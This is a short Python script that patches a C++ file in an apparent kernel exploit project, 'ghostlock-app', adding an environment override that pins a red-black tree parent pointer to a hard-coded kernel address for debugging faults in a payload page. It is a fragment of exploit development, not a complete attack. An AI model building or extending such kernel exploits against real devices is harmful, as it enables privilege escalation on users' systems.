p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "            const uint64_t child_parent =",
    "                    static_cast<uint64_t>(session::g_exploit_session.heap.current.base) +",
    "                    env_off(\"GLK_PARENT_OFF\", 0xE00ULL);",
])
assert old in s, "child_parent not found"

new = nl.join([
    "            /* GLK_PARENT_RAW pins the arm's parent node to an absolute address,",
    "             * which isolates whether a fault comes from the payload page's",
    "             * kernel alias (parent = pc & ~3 is dereferenced by",
    "             * __rb_change_child) or from the target itself. */",
    "            const uint64_t child_parent =",
    "                    std::getenv(\"GLK_PARENT_RAW\") != nullptr",
    "                        ? env_off(\"GLK_PARENT_RAW\", 0xffffff8003d2e900ULL)",
    "                        : static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.base) +",
    "                                  env_off(\"GLK_PARENT_OFF\", 0xE00ULL);",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_PARENT_RAW added")
